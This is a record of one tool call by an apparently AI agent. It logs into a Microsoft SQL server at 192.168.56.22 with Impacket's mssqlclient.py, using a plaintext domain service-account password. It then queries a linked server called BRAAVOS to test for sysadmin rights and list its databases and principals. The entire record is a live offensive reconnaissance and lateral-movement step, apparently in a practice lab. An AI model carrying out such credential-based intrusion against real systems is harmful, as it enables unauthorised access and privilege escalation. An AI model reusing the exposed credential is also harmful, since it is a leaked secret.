# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","command":"python3 - \u003c\u003c'PY'\nqs=[\n\"SELECT * FROM OPENQUERY([BRAAVOS], 'SELECT SYSTEM_USER AS u, IS_SRVROLEMEMBER(''sysadmin'') AS sa')\",\n\"EXEC ('SELECT SYSTEM_USER AS u, IS_SRVROLEMEMBER(''sysadmin'') AS sa') AT [BRAAVOS]\",\n\"EXEC ('SELECT name FROM sys.databases') AT [BRAAVOS]\",\n\"EXEC ('SELECT name, type_desc FROM sys.server_principals') AT [BRAAVOS]\",\n]\nopen('/tmp/sq3.txt','w').write('\\n'.join(qs)+'\\nexit\\n')\nprint(open('/tmp/sq3.txt').read())\nPY\ntimeout 90 mssqlclient.py 'NORTH/sql_svc:YouWillNotKerboroast1ngMeeeeee@192.168.56.22' -windows-auth -port 1433 \u003c /tmp/sq3.txt 2\u003e\u00261 | grep -v Cryptography | tail -40","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nqs=[\n\"SELECT * FROM OPENQUERY([BRAAVOS], 'SELECT SYSTEM_USER AS u, IS_SRVROLEMEMBER(''sysadmin'') AS sa')\",\n\"EXEC ('SELECT SYSTEM_USER AS u, IS_SRVROLEMEMBER(''sysadmin'') AS sa') AT [BRAAVOS]\",\n\"EXEC ('SELECT name FROM sys.databases') AT [BRAAVOS]\",\n\"EXEC ('SELECT name, type_desc FROM sys.server_principals') AT [BRAAVOS]\",\n]\nopen('/tmp/sq3.txt','w').write('\\n'.join(qs)+'\\nexit\\n')\nprint(open('/tmp/sq3.txt').read())\nPY\ntimeout 90 mssqlclient.py 'NORTH/sql_svc:YouWillNotKerboroast1ngMeeeeee@192.168.56.22' -windows-auth -port 1433 \u003c /tmp/sq3.txt 2\u003e\u00261 | grep -v Cryptography | tail -40","timeout":150},"identifier":"mssql_linked_server_probe"}
```

